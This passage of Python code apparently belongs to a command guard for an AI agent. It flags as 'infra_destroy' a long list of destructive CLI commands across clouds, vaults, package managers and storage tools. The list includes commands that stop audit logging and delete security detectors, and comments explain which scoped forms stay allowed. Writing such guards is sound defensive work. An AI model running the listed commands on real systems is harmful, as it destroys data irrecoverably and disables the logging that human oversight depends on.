            "acm-pca", "delete-certificate-authority"]:
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["privateca", "roots", "delete"],
            ["privateca", "subordinates", "delete"]):
        hits.append("infra_destroy")
    # Whole config-store teardown: the Azure App
    # Configuration store (delete, and purge of the
    # soft-deleted store) and the GCP Runtime Config
    # config with every variable and waiter under it.
    # Scoped forms stay allowed: single key, flag, and
    # variable deletes, recover and read forms, and leaf
    # SSM parameter deletes.
    if cmd == "az" and sub[:2] in (
            ["appconfig", "delete"],
            ["appconfig", "purge"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] == [
            "runtime-config", "configs", "delete"]:
        hits.append("infra_destroy")
    if cmd == "vault" and (
            sub[:3] == ["kv", "metadata", "delete"]
            or sub[:2] == ["kv", "destroy"]
            or sub[:2] == ["secrets", "disable"]
            or (sub[:1] == ["delete"] and len(sub) > 1
                and sub[1].startswith("transit/keys/"))):
        hits.append("infra_destroy")
    # The same key destruction on the other clouds: OCI
    # schedule-deletion (key, key version, and the vault with
    # every key in it), IBM Key Protect key and keystore
    # delete plus the HSM zeroize, and Scaleway Key Manager
    # delete and delete-key-material. Cancel-deletion,
    # disable, restore, and read forms stay allowed: they are
    # the reversible side of the same lifecycle.
    if cmd == "oci" and sub[:3] == ["kms", "management", "key"] \
            and sub[3:4] == ["schedule-deletion"]:
        hits.append("infra_destroy")
    if cmd == "oci" and sub[:4] in (
            ["kms", "management", "key-version",
             "schedule-deletion"],
            ["kms", "management", "vault",
             "schedule-deletion"]):
        hits.append("infra_destroy")
    if cmd == "oci" and sub[:3] == [
            "vault", "secret-version", "schedule-deletion"]:
        hits.append("infra_destroy")
    if cmd == "ibmcloud" and (
            sub[:3] in (["kp", "key", "delete"],
                        ["kp", "keystore", "delete"])
            or sub[:3] == ["hpcs", "uko", "managed-key-delete"]
            or sub[:2] == ["tke", "cryptounit-zeroize"]):
        hits.append("infra_destroy")
    if cmd == "scw" and sub[:3] in (
            ["keymanager", "key", "delete"],
            ["keymanager", "key", "delete-key-material"]):
        hits.append("infra_destroy")
    if cmd == "op" and sub[:2] == ["vault", "delete"]:
        hits.append("infra_destroy")
    if cmd == "bw" and (
            sub[:1] == ["purge"]
            or (sub[:2] == ["delete", "item"]
                and "--permanent" in sub)):
        hits.append("infra_destroy")
    if cmd == "doppler" and sub[:2] == ["projects", "delete"]:
        hits.append("infra_destroy")
    # Splunk CLI index teardown: remove index
    # deletes the data directories and the
    # indexes.conf stanza, clean eventdata
    # permanently deletes all data in one index or,
    # without -index, every index on the host. The
    # ACS bulk-delete form wipes every listed Cloud
    # index. Listing, searching (including SPL
    # pipe-to-delete, which only hides events), and
    # restart forms stay allowed.
    if cmd == "splunk" and sub[:2] in (
            ["remove", "index"], ["clean", "eventdata"]):
        hits.append("infra_destroy")
    if cmd == "acs" and sub[:2] == ["indexes", "bulk-delete"]:
        hits.append("infra_destroy")
    if cmd in ("gpg", "gpg2") and any(
            a in ("--delete-secret-keys",
                  "--delete-secret-and-public-keys")
            for a in args):
        hits.append("infra_destroy")
    if cmd == "pass" and sub[:1] in (["rm"], ["remove"], ["delete"]) \
            and ("r" in short or "recursive" in longs):
        hits.append("infra_destroy")
    if cmd == "gopass" and sub[:1] in (
            ["rm"], ["remove"], ["delete"]) and (
            "r" in short or "recursive" in longs):
        hits.append("infra_destroy")
    # Databricks whole-resource deletes the workspace
    # recursive-root rule above does not reach: clusters
    # permanent-delete removes the cluster for good
    # (plain clusters delete only terminates it and the
    # definition survives), jobs delete removes the job
    # definition and its run history, and bundle destroy
    # tears down every resource the bundle deployed.
    # Listing, cancel-run, bundle deploy/validate, and a
    # single workspace object delete stay allowed. OCI
    # db database and pluggable-database delete remove
    # the database itself; get, list, and one backup
    # delete stay allowed.
    if cmd == "databricks" and sub[:2] in (
            ["clusters", "permanent-delete"],
            ["jobs", "delete"], ["bundle", "destroy"]):
        hits.append("infra_destroy")
    if cmd == "oci" and sub[:3] in (
            ["db", "database", "delete"],
            ["db", "pluggable-database", "delete"]):
        hits.append("infra_destroy")
    # Headscale user delete removes the user with its
    # keys, and --with-nodes takes its nodes too; the
    # old destroy spelling is the same teardown. One
    # node delete, listing, and creating a user stay
    # allowed. FoundationDB clearrange is a bulk range
    # clear with no prompt, and the full-range forms
    # wipe the user keyspace, so any clearrange gates;
    # a single clear and getrange stay allowed. Tencent
    # Cloud database instance teardown actions delete
    # the instance data unrecoverably; Describe and
    # create forms stay allowed.
    if cmd == "headscale" and sub[:2] in (
            ["users", "delete"], ["users", "rm"],
            ["users", "destroy"]):
        hits.append("infra_destroy")
    if cmd == "fdbcli" and any(
            a.strip().startswith("clearrange")
            and (len(a.strip()) == 10
                 or not a.strip()[10].isalnum())
            for a in args):
        hits.append("infra_destroy")
    if cmd == "tccli" and len(sub) >= 2 and sub[0] in (
            "cdb", "postgres", "mariadb", "sqlserver",
            "dcdb") and sub[1] in (
            "DestroyDBInstance", "DeleteDBInstance",
            "TerminateDBInstance", "DestroyHourDBInstance",
            "DeleteDB", "DeleteClusterDatabase"):
        hits.append("infra_destroy")
    # Whole-identity destruction: the principal, pool, realm,
    # or account itself, where every credential under it stops
    # working with no undo on the far side. Scoped credential
    # rotation stays allowed: deleting one access key or one
    # service-account key while the principal lives is the
    # normal rotation path, as are read forms and reversible
    # disables.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["iam", "delete-user"],
            ["iam", "delete-role"],
            ["iam", "delete-group"],
            ["iam", "delete-policy"],
            ["identitystore", "delete-user"],
            ["identitystore", "delete-group"],
            ["verifiedpermissions", "delete-policy-store"],
            ["iam", "delete-saml-provider"],
            ["iam", "delete-open-id-connect-provider"],
            ["organizations", "close-account"],
            ["cognito-idp", "delete-user-pool"],
            ["cognito-identity", "delete-identity-pool"],
            ["acm", "delete-certificate"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:3] == ["iam", "service-accounts", "delete"]
            or sub[:3] == ["identity", "groups", "delete"]
            or sub[:3] == ["iam", "roles", "delete"]
            or sub[:3] == ["iam", "workforce-pools", "delete"]
            or sub[:3] == ["iam", "workload-identity-pools",
                           "delete"]
            or sub[:3] == ["compute", "ssl-certificates",
                           "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["ad", "user", "delete"],
            ["ad", "sp", "delete"],
            ["ad", "app", "delete"],
            ["ad", "group", "delete"],
            ["role", "definition", "delete"])
            or sub[:2] == ["identity", "delete"]):
        hits.append("infra_destroy")
    if cmd == "vault" and sub[:2] == ["auth", "disable"]:
        hits.append("infra_destroy")
    # The same whole-identity line in the self-hosted identity
    # stores: etcd user/role delete and auth disable (auth off
    # cluster-wide), Consul and Nomad ACL policy, role,
    # auth-method, and binding-rule delete, and vault policy
    # delete remove the principal, policy, or login path itself
    # with no undo on the far side, like the IAM deletes above.
    # Scoped forms stay allowed: deleting or revoking one token
    # is credential rotation, removing one etcd member leaves
    # the cluster standing, and list/read/write forms are
    # ordinary administration.
    if cmd == "etcdctl" and (sub[:2] in (
            ["user", "delete"], ["role", "delete"],
            ["auth", "disable"])):
        hits.append("infra_destroy")
    if cmd in ("consul", "nomad") and sub[:3] in (
            ["acl", "policy", "delete"],
            ["acl", "role", "delete"],
            ["acl", "auth-method", "delete"],
            ["acl", "binding-rule", "delete"]):
        hits.append("infra_destroy")
    if cmd == "vault" and sub[:2] == ["policy", "delete"]:
        hits.append("infra_destroy")
    # Whole-tenant and whole-environment wipes in the same
    # shape: a Vault or Consul namespace and a Consul admin
    # partition hold every secret, service, and policy under
    # them, a conda-family environment remove (or remove
    # --all) deletes the environment itself, mise uninstall
    # --all removes every installed tool version, and a
    # Sanity dataset delete removes every document in it.
    # Scoped forms stay allowed: namespace lock/read/list,
    # removing one package, one mise tool version or plugin,
    # deleting one Sanity document, and dry runs.
    if cmd == "vault" and sub[:2] == ["namespace", "delete"]:
        hits.append("infra_destroy")
    if cmd == "consul" and sub[:2] in (
            ["namespace", "delete"], ["partition", "delete"]):
        hits.append("infra_destroy")
    # Raft peer removal in Nomad or Consul drops a server
    # from quorum; enough removals lose quorum and the
    # cluster state with it. List-peers, gossip and root
    # keyring remove (single key rotation), force-leave,
    # and members stay allowed.
    if cmd in ("consul", "nomad") and sub[:3] == [
            "operator", "raft", "remove-peer"]:
        hits.append("infra_destroy")
    if cmd in ("conda", "mamba", "micromamba") and not dry_run \
            and not any(a.startswith("-")
                        and not a.startswith("--")
                        and "d" in a[1:] for a in sub[1:]) \
            and (sub[:2] == ["env", "remove"]
                 or (sub[:1] in (["remove"], ["uninstall"])
                     and "--all" in sub)):
        hits.append("infra_destroy")
    if cmd == "mise" and not dry_run and (
            (sub[:1] == ["uninstall"]
             and ("--all" in sub or "-a" in sub))
            or (sub[:2] == ["plugins", "uninstall"]
                and ("--all" in sub or "-a" in sub))):
        hits.append("infra_destroy")
    # Sanity is normally run through npx (sanity@latest), so
    # key on the wrapper-unwrapped command like the database
    # CLIs above.
    if (db_cmd == "sanity" or db_cmd.startswith("sanity@")) \
            and db_sub[:2] in (
                ["datasets", "delete"], ["dataset", "delete"]):
        hits.append("infra_destroy")
    # Whole-toolchain self-removal: mise implode and rvm
    # implode (alias seppuku) remove the manager plus every
    # installed tool or Ruby, rustup self uninstall removes
    # rustup and every toolchain, pipx uninstall-all and uv
    # tool/python uninstall --all remove every installed
    # application or managed Python. Scoped forms stay
    # allowed: removing one tool, version, or toolchain, and
    # the mise implode dry run (--dry-run/-n only previews).
    if cmd == "mise" and sub[:1] == ["implode"] \
            and not dry_run and "-n" not in sub:
        hits.append("infra_destroy")
    if cmd == "rvm" and sub[:1] in (["implode"], ["seppuku"]):
        hits.append("infra_destroy")
    if cmd == "rustup" and sub[:2] == ["self", "uninstall"]:
        hits.append("infra_destroy")
    if cmd == "pipx" and sub[:1] == ["uninstall-all"]:
        hits.append("infra_destroy")
    if cmd == "uv" and sub[:2] in (
            ["tool", "uninstall"], ["python", "uninstall"]) \
            and "--all" in sub:
        hits.append("infra_destroy")
    # Mass package/toolchain removal on Windows and .NET:
    # choco uninstall all is Chocolatey's documented keyword
    # for every package, scoop uninstall scoop removes Scoop
    # and everything installed with it, dotnet workload
    # clean --all removes every workload pack, and
    # dotnet-core-uninstall remove --all removes every SDK
    # or runtime. gh codespace/cache delete --all wipe every
    # codespace or Actions cache. Scoped forms stay allowed:
    # one package (including --all-versions of one package),
    # plain workload clean (orphaned packs only),
    # --all-but/--all-below (named versions kept), the
    # dry-run/whatif previews, and one codespace/cache.
    if cmd == "choco" and sub[:2] == ["uninstall", "all"]:
        hits.append("infra_destroy")
    if cmd == "scoop" and sub[:2] == ["uninstall", "scoop"]:
        hits.append("infra_destroy")
    if cmd == "dotnet" and sub[:2] == ["workload", "clean"] \
            and "--all" in sub:
        hits.append("infra_destroy")
    if cmd == "dotnet-core-uninstall" \
            and sub[:1] == ["remove"] and "--all" in sub \
            and "--whatif" not in sub and not dry_run:
        hits.append("infra_destroy")
    if cmd == "gh" and sub[:2] in (
            ["codespace", "delete"], ["cache", "delete"]) \
            and "--all" in sub:
        hits.append("infra_destroy")
    # Mass system-package removal: FreeBSD pkg delete
    # -a/--all deletes every installed package (-fa also
    # removes pkg itself; the -n/--dry-run preview stays
    # allowed), OpenBSD pkg_delete -X deletes everything
    # except the packages named after it (its -a only
    # deletes unused dependencies there, so -a is not
    # gated), MacPorts port uninstall installed/active
    # uninstalls the whole installed set (inactive/leaves
    # cleanup and one port stay allowed), nix profile
    # remove --all removes every package in the profile,
    # and kind delete clusters --all tears down every
    # local cluster (the singular form was already gated).
    if cmd == "pkg" and sub[:1] == ["delete"] and not dry_run \
            and "--dry-run" not in sub and not any(
                a.startswith("-") and not a.startswith("--")
                and "n" in a[1:] for a in sub[1:]) and (
                "--all" in sub or any(
                    a.startswith("-")
                    and not a.startswith("--")
                    and "a" in a[1:] for a in sub[1:])):
        hits.append("infra_destroy")
    if cmd == "pkg_delete" and any(
            a.startswith("-") and not a.startswith("--")
            and "X" in a[1:] for a in args):
        hits.append("infra_destroy")
    if cmd == "port" and sub[:1] == ["uninstall"] \
            and any(a in ("installed", "active")
                    for a in sub[1:]):
        hits.append("infra_destroy")
    if cmd == "nix" and sub[:2] == ["profile", "remove"] \
            and "--all" in sub:
        hits.append("infra_destroy")
    if cmd == "kind" and sub[:2] == ["delete", "clusters"] \
            and "--all" in sub:
        hits.append("infra_destroy")
    if cmd == "certbot" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    if cmd in ("kcadm", "kcadm.sh") and sub[:1] == ["delete"] \
            and any(a.startswith("realms/") for a in sub[1:]):
        hits.append("infra_destroy")
    # Chronosphere chronoctl deletes are
    # `chronoctl <resource> delete <slug>`.
    # Bucket, resource-pool, team, and
    # service-account deletes tear down tenant
    # structure, retention and routing, and
    # access, so they gate. Scoped config
    # deletes (collections, dashboards,
    # monitors, rules, integrations), list,
    # read, create, update, and scaffold stay
    # allowed.
    if cmd == "chronoctl" and len(sub) >= 2 \
            and sub[0] in ("buckets", "resource-pools",
                           "teams", "service-accounts") \
            and sub[1] == "delete":
        hits.append("infra_destroy")
    # MLflow gc permanently deletes runs and
    # experiments already in the deleted
    # lifecycle stage, artifacts and metadata
    # included. The bare form sweeps everything
    # deleted, and --experiment-ids, --older-than,
    # and --all-workspaces widen it, so those
    # gate. --run-ids alone is scoped permanent
    # cleanup of named already-deleted runs and
    # stays allowed, as do the soft-delete
    # experiments/runs delete forms (restorable)
    # and restore/list.
    if cmd == "mlflow" and sub[:1] == ["gc"]:
        flags = [a.split("=", 1)[0] for a in sub[1:]]
        widening = any(f in ("--experiment-ids",
                             "--older-than",
                             "--all-workspaces")
                       for f in flags)
        if widening or "--run-ids" not in flags:
            hits.append("infra_destroy")
    # Codefresh CLI teardown mirrors the API:
    # `codefresh delete project <name>` and
    # `codefresh delete pipeline <name>` remove
    # the project or pipeline with no trash or
    # undo. Single git-trigger deletes, get,
    # create, run, and terminate stay allowed.
    if cmd == "codefresh" and sub[:2] in (
            ["delete", "project"],
            ["delete", "pipeline"]):
        hits.append("infra_destroy")
    # Inngest CLI teardown mirrors the API, but
    # only with --prod: without it the request
    # goes to the local Dev Server. delete-app
    # cancels the app's runs and stops workers;
    # patch-env --is-archived true stops every
    # function in the environment triggering.
    # Unarchive, sync-app, function archive, and
    # local forms stay allowed.
    if cmd in ("inngest", "inngest-cli") \
            and "--prod" in sub and (
                "delete-app" in sub
                or ("patch-env" in sub and any(
                    a in ("--is-archived=true",
                          "--is-archived=True")
                    or (a == "--is-archived"
                        and i + 1 < len(sub)
                        and sub[i + 1].lower() == "true")
                    for i, a in enumerate(sub)))):
        hits.append("infra_destroy")
    # Whole-network / DNS / edge destruction: the zone, VPC,
    # load balancer, API, distribution, tunnel, Bastion host,
    # NAT gateway, Cloud Router, VPN gateway, ExpressRoute
    # circuit, Interconnect connection, Direct Connect
    # connection or gateway, Virtual WAN, virtual hub,
    # Transit Gateway hub, or Route Server every
    # workload is reached through (or egresses through),
    # with no undo on the far side. The public-IP
    # identity-release forms are the same shape at leaf
    # scale: releasing an Elastic IP, deleting an Azure
    # public IP, or deleting a reserved GCP address
    # returns the address DNS and allowlists pin to back
    # to the pool with no guaranteed recovery, and a
    # detached NIC/ENI delete takes the private-IP
    # reservations and public-IP association with it.
    # Scoped forms stay allowed: deleting one record,
    # subnet, security group, listener, firewall rule,
    # VPN connection or tunnel, VLAN attachment, virtual
    # interface, hub connection, Transit Gateway
    # attachment or route table, or Route Server
    # peering, Bastion session connects, one BGP peer,
    # disassociate/dissociate moves that keep the
    # address allocated, and read forms.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["route53", "delete-hosted-zone"],
            ["route53domains", "delete-domain"],
            ["ec2", "delete-vpc"],
            ["cloudfront", "delete-distribution"],
            ["apigateway", "delete-rest-api"],
            ["apigatewayv2", "delete-api"],
            ["elbv2", "delete-load-balancer"],
            ["elb", "delete-load-balancer"],
            ["directconnect", "delete-connection"],
            ["directconnect",
             "delete-direct-connect-gateway"],
            ["directconnect", "delete-lag"],
            ["directconnect", "delete-interconnect"],
            ["ec2", "delete-transit-gateway"],
            ["ec2", "release-address"],
            ["ec2", "delete-network-interface"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:3] == ["dns", "managed-zones", "delete"]
            or sub[:3] == ["compute", "networks", "delete"]
            or sub[:3] == ["compute", "forwarding-rules",
                           "delete"]
            or sub[:3] == ["compute", "addresses",
                           "delete"]
            or sub[:3] == ["compute", "routers", "delete"]
            or sub[:3] == ["compute", "vpn-gateways",
                           "delete"]
            or sub[:3] == ["compute", "target-vpn-gateways",
                           "delete"]
            or sub[:3] == ["compute", "interconnects",
                           "delete"]
            or sub[:4] == ["compute", "routers", "nats",
                           "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:3] in (
            ["network", "vnet", "delete"],
            ["network", "dns", "zone"],
            ["network", "private-dns", "zone"],
            ["network", "bastion", "delete"],
            ["network", "vnet-gateway", "delete"],
            ["network", "express-route", "delete"],
            ["network", "vwan", "delete"],
            ["network", "vhub", "delete"],
            ["network", "vpn-gateway", "delete"],
            ["network", "routeserver", "delete"],
            ["network", "application-gateway", "delete"],
            ["network", "nic", "delete"],
            ["network", "public-ip", "delete"])
            or sub[:4] == ["network", "nat", "gateway",
                           "delete"]) \
            and (sub[:3] not in (["network", "dns", "zone"],
                                 ["network", "private-dns",
                                  "zone"])
                 or sub[3:4] == ["delete"]):
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:3] in (
            ["compute", "domain", "delete"],
            ["compute", "load-balancer", "delete"]):
        hits.append("infra_destroy")
    if cmd == "hcloud" and sub[:2] in (
            ["network", "delete"],
            ["load-balancer", "delete"]):
        hits.append("infra_destroy")
    if cmd == "openstack" and sub[:2] == ["network", "delete"]:
        hits.append("infra_destroy")
    if cmd == "linode-cli" and sub[:2] in (
            ["domains", "delete"],
            ["nodebalancers", "delete"]):
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and (
            sub[:3] == ["dns", "domain", "delete"]
            or sub[:2] == ["load-balancer", "delete"]):
        hits.append("infra_destroy")
    if cmd == "cloudflared" and sub[:2] == ["tunnel", "delete"]:
        hits.append("infra_destroy")
    # Whole-storage destruction: the bucket, filesystem, volume,
    # disk, snapshot, or backup vault the data itself sits in,
    # with no undo on the far side. The recovery remnants are
    # the same shape: the backup plan or lifecycle policy that
    # makes future recovery points, a recovery point, database
    # or filesystem backup, or machine image itself, and the
    # archive vault. Scoped forms stay allowed: deleting one
    # object, blob, or archive, one backup selection inside a
    # surviving plan, deregistering an image whose snapshot
    # remains, detaching a volume, creating or listing
    # snapshots, and read forms.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["efs", "delete-file-system"],
            ["fsx", "delete-file-system"],
            ["fsx", "delete-backup"],
            ["backup", "delete-backup-vault"],
            ["backup", "delete-backup-plan"],
            ["backup", "delete-recovery-point"],
            ["backup",
             "delete-backup-vault-lock-configuration"],
            ["dlm", "delete-lifecycle-policy"],
            ["rds", "delete-db-snapshot"],
            ["rds", "delete-db-cluster-snapshot"],
            ["glacier", "delete-vault"],
            ["ec2", "delete-volume"],
            ["ec2", "delete-snapshot"],
            ["ec2", "delete-launch-template"],
            ["ec2", "delete-launch-template-versions"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:3] in (["storage", "buckets", "delete"],
                        ["compute", "disks", "delete"],
                        ["compute", "snapshots", "delete"],
                        ["compute", "images", "delete"],
                        ["compute", "machine-images", "delete"],
                        ["compute", "instance-templates",
                         "delete"],
                        ["backup-dr", "backup-vaults", "delete"],
                        ["sql", "backups", "delete"],
                        ["filestore", "instances", "delete"])
            or (sub[:2] == ["storage", "rm"]
                and any(a in ("-r", "--recursive") for a in sub)
                and any(re.fullmatch(
                    r"gs://[^/]+/?(?:\*\*)?", a) for a in sub))):
        hits.append("infra_destroy")
    if cmd == "az" and (sub[:2] in (
            ["disk", "delete"], ["snapshot", "delete"],
            ["image", "delete"])
            or sub[:3] in (["storage", "account", "delete"],
                           ["storage", "container", "delete"],
                           ["storage", "share", "delete"],
                           ["backup", "vault", "delete"],
                           ["dataprotection", "backup-vault",
                            "delete"],
                           ["sig", "image-version", "delete"])
            or sub[:4] == ["sig", "gallery-application",
                           "version", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and sub[:3] == ["backup", "protection",
                                   "disable"] and any(
            a == "--delete-backup-data=true"
            or (a == "--delete-backup-data"
                and sub[i + 1:i + 2] == ["true"])
            for i, a in enumerate(sub)):
        hits.append("infra_destroy")
    # Deregistering an AMI with its snapshots destroys
    # the recovery points too; plain deregister-image
    # keeps them and stays allowed, as does --dry-run.
    if cmd == "aws" and not dry_run \
            and sub[:2] == ["ec2", "deregister-image"] \
            and "--delete-associated-snapshots" in sub:
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:3] in (
            ["compute", "volume", "delete"],
            ["compute", "snapshot", "delete"]):
        hits.append("infra_destroy")
    if cmd == "hcloud" and sub[:2] == ["volume", "delete"]:
        hits.append("infra_destroy")
    if cmd == "openstack" and (
            sub[:2] == ["volume", "delete"]
            or sub[:3] == ["volume", "snapshot", "delete"]):
        hits.append("infra_destroy")
    if cmd == "linode-cli" and sub[:2] == ["volumes", "delete"]:
        hits.append("infra_destroy")
    if cmd == "vultr-cli" and sub[:2] == ["block-storage", "delete"]:
        hits.append("infra_destroy")
    if cmd in ("docker", "podman", "nerdctl", "finch") \
            and sub[:2] in (
                ["volume", "rm"], ["volume", "remove"]):
        hits.append("infra_destroy")
    # Local volume managers are the same shape on the host: a
    # dataset or logical volume destroy takes every file in it.
    # Destroying one named snapshot (@name) stays allowed, but
    # a snapshot range (@first%last), a comma list, or -r/-R
    # (descendants, clones and their children) is mass
    # snapshot deletion. The -n form only prints.
    if cmd == "zfs" and sub[:1] == ["destroy"]:
        zfs_short, _ = _short_flags(sub[1:])
        if "n" not in zfs_short and (
                zfs_short & {"r", "R"}
                or any("@" not in a or "%" in a or "," in a
                       for a in _targets(sub[1:]))):
            hits.append("infra_destroy")
    # Rolling back with -r/-R destroys every snapshot newer
    # than the target (and clones under -R) to get there.
    # A plain rollback to the latest snapshot, snapper
    # rollback, and timeshift --restore overwrite current
    # state with one named snapshot, a scoped recovery like
    # git reset --hard, and stay allowed.
    if cmd == "zfs" and sub[:1] == ["rollback"]:
        zfs_short, _ = _short_flags(sub[1:])
        if zfs_short & {"r", "R"}:
            hits.append("infra_destroy")
    if cmd in ("lvremove", "vgremove") and _targets(args):
        hits.append("infra_destroy")
    # Alternate spellings of teardown already gated under its
    # first name: the lvm multi-call wrapper in front of
    # lvremove/vgremove/pvremove, etcdctl del --from-key (the
    # unbounded range delete, like the --prefix form above),
    # the nix generation wipes behind nix-collect-garbage -d
    # (nix-env --delete-generations old, bare nix profile
    # wipe-history, nix-store --gc --delete-old), and the
    # Hetzner snapshot/backup image delete behind the doctl
    # snapshot delete. Scoped forms stay allowed: lvm reads,
    # one etcd key, numbered generations, an --older-than
    # retention window, dry runs, and image listing.
    if cmd == "lvm" and sub[:1] in (
            ["lvremove"], ["vgremove"], ["pvremove"]) \
            and _targets(sub[1:]):
        hits.append("infra_destroy")
    if cmd == "nix-env" and not dry_run and (
            "--delete-generations=old" in args
            or ("--delete-generations" in args
                and "old" in args)):
        hits.append("infra_destroy")
    if cmd == "nix" and not dry_run \
            and sub[:2] == ["profile", "wipe-history"] \
            and not any(a == "--older-than"
                        or a.startswith("--older-than=")
                        for a in sub):
        hits.append("infra_destroy")
    if cmd == "nix-store" and "--gc" in args \
            and "--delete-old" in args:
        hits.append("infra_destroy")
    if cmd == "hcloud" and sub[:2] == ["image", "delete"]:
        hits.append("infra_destroy")
    # Whole deployed-app / stack / registry destruction: the
    # running app, function, service, stack, or image/package
    # registry itself through the deploy tool an agent reaches
    # for, with no undo on the far side. Scoped and read forms
    # stay allowed: deploy/diff/synth/build, describe/list/show,
    # deleting one image, one event rule, or a function's
    # concurrency config. The npx/bunx wrapper these tools are
    # normally run through does not hide the subcommand (db_cmd
    # above unwraps it).
    if db_cmd in ("cdk", "aws-cdk") and db_sub[:1] == ["destroy"]:
        hits.append("infra_destroy")
    if db_cmd in ("serverless", "sls", "sst") \
            and db_sub[:1] == ["remove"]:
        hits.append("infra_destroy")
    if cmd == "sam" and sub[:1] == ["delete"]:
        hits.append("infra_destroy")
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["lambda", "delete-function"],
            ["ecs", "delete-cluster"],
            ["ecs", "delete-service"],
            ["ecr", "delete-repository"],
            ["ecr-public", "delete-repository"],
            ["codeartifact", "delete-domain"],
            ["codeartifact", "delete-repository"],
            ["stepfunctions", "delete-state-machine"],
            ["events", "delete-event-bus"],
            ["amplify", "delete-app"],
            ["elasticbeanstalk", "delete-application"],
            ["lightsail", "delete-instance"],
            ["lightsail", "delete-relational-database"],
            ["lightsail", "delete-domain"],
            ["lightsail", "delete-load-balancer"],
            ["lightsail", "delete-container-service"],
            ["lightsail", "delete-bucket"],
            ["lightsail", "delete-disk"],
            ["lightsail", "delete-distribution"]):
        hits.append("infra_destroy")
    if cmd == "gcloud" and (
            sub[:2] == ["functions", "delete"]
            or sub[:3] in (["run", "services", "delete"],
                           ["artifacts", "repositories",
                            "delete"],
                           ["app", "services", "delete"])):
        hits.append("infra_destroy")
    if cmd == "az" and sub[:2] in (
            ["functionapp", "delete"], ["webapp", "delete"],
            ["acr", "delete"], ["containerapp", "delete"]):
        hits.append("infra_destroy")
    if cmd == "doctl" and sub[:2] in (
            ["apps", "delete"], ["registry", "delete"]):
        hits.append("infra_destroy")
    if cmd == "firebase" and sub[:1] == ["functions:delete"]:
        hits.append("infra_destroy")
    if cmd == "supabase" and sub[:2] == ["functions", "delete"]:
        hits.append("infra_destroy")
    # Whole data / analytics / ML platform destruction: the
    # search domain, catalog database, cluster, endpoint, or
    # workspace itself, including the managed database engines
    # the earlier data-store pass did not name. The AI/ML
    # remnants are the same shape: the agent, guardrail,
    # knowledge base, model, notebook, feature group, dataset
    # group, collection, classifier, or bot itself, and the
    # dataset, index, or ML workspace holding it. Read forms
    # and scoped deletes stay allowed: describe/list/show, one
    # Glue table, an Athena work group deleted without the
    # recursive option (which refuses while queries remain), a
    # SageMaker endpoint config, one data source, user profile,
    # or space inside a surviving knowledge base or domain, one
    # custom job, and one model version.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["opensearch", "delete-domain"],
            ["es", "delete-elasticsearch-domain"],
            ["emr", "terminate-clusters"],
            ["glue", "delete-database"],
            ["firehose", "delete-delivery-stream"],
            ["sagemaker", "delete-endpoint"],
            ["sagemaker", "delete-domain"],
            ["bedrock-agent", "delete-agent"],
            ["bedrock", "delete-guardrail"],
            ["bedrock-agent", "delete-knowledge-base"],
            ["sagemaker", "delete-model"],
            ["sagemaker", "delete-notebook-instance"],
            ["sagemaker", "delete-feature-group"],
            ["sagemaker", "delete-project"],
            ["sagemaker", "delete-pipeline"],
            ["sagemaker", "delete-model-package-group"],
            ["forecast", "delete-dataset-group"],
            ["personalize", "delete-dataset-group"],
            ["rekognition", "delete-collection"],
            ["comprehend", "delete-document-classifier"],
            ["lexv2-models", "delete-bot"],
            ["mwaa", "delete-environment"],
            ["neptune", "delete-db-cluster"],
            ["docdb", "delete-db-cluster"],
            ["timestream-write", "delete-database"],
            ["qldb", "delete-ledger"],
            ["memorydb", "delete-cluster"],
            ["dax", "delete-cluster"],
            ["keyspaces", "delete-keyspace"],
            ["quicksight", "delete-account-subscription"]):
        hits.append("infra_destroy")
    if cmd == "aws" and not dry_run \
            and sub[:2] == ["athena", "delete-work-group"] \
            and "--recursive-delete-option" in sub:
        hits.append("infra_destroy")
    if cmd == "gcloud" and sub[:3] in (
            ["dataproc", "clusters", "delete"],
            ["composer", "environments", "delete"],
            ["ai", "endpoints", "delete"],
            ["ai", "models", "delete"],
            ["ai", "datasets", "delete"],
            ["ai", "feature-groups", "delete"],
            ["ai", "index-endpoints", "delete"],
            ["ai", "indexes", "delete"],
            ["notebooks", "instances", "delete"],
            ["workbench", "instances", "delete"]):
        hits.append("infra_destroy")
    if cmd == "az" and (
            sub[:2] in (["datafactory", "delete"],
                        ["bot", "delete"])
            or sub[:3] in (["search", "service", "delete"],
                           ["databricks", "workspace", "delete"],
                           ["synapse", "workspace", "delete"],
                           ["cognitiveservices", "account",
                            "delete"],
                           ["ml", "workspace", "delete"],
                           ["ml", "online-endpoint", "delete"],
                           ["ml", "batch-endpoint", "delete"])):
        hits.append("infra_destroy")
    # Observability and audit destruction: deleting or disabling
    # the trail, detector, log group, dashboard, or recorder
    # itself, so the record of everything after it is gone too.
    # Stopping audit logging counts: the gap it leaves cannot be
    # reconstructed. Read forms and scoped deletes stay allowed:
    # describe/list/get/show, start-logging, one log stream, one
    # subscription filter, one canary, one metric alert rule.
    if cmd == "aws" and not dry_run and sub[:2] in (
            ["cloudtrail", "delete-trail"],
            ["cloudtrail", "stop-logging"],
            ["cloudtrail", "delete-event-data-store"],
            ["guardduty", "delete-detector"],
            ["guardduty",
             "disassociate-from-master-account"],
            ["guardduty",
             "disassociate-from-administrator-account"],
            ["logs", "delete-log-group"],
            ["cloudwatch", "delete-dashboards"],
            ["cloudwatch", "delete-alarms"],
            ["securityhub", "disable-security-hub"],
            ["securityhub",
             "disassociate-from-master-account"],
            ["securityhub",
             "disassociate-from-administrator-account"],
            ["configservice", "delete-configuration-recorder"],
            ["configservice", "stop-configuration-recorder"],
            ["configservice", "delete-delivery-channel"],
            ["configservice", "delete-config-rule"],
            ["configservice",
             "delete-organization-config-rule"],
            ["inspector2", "disable"],
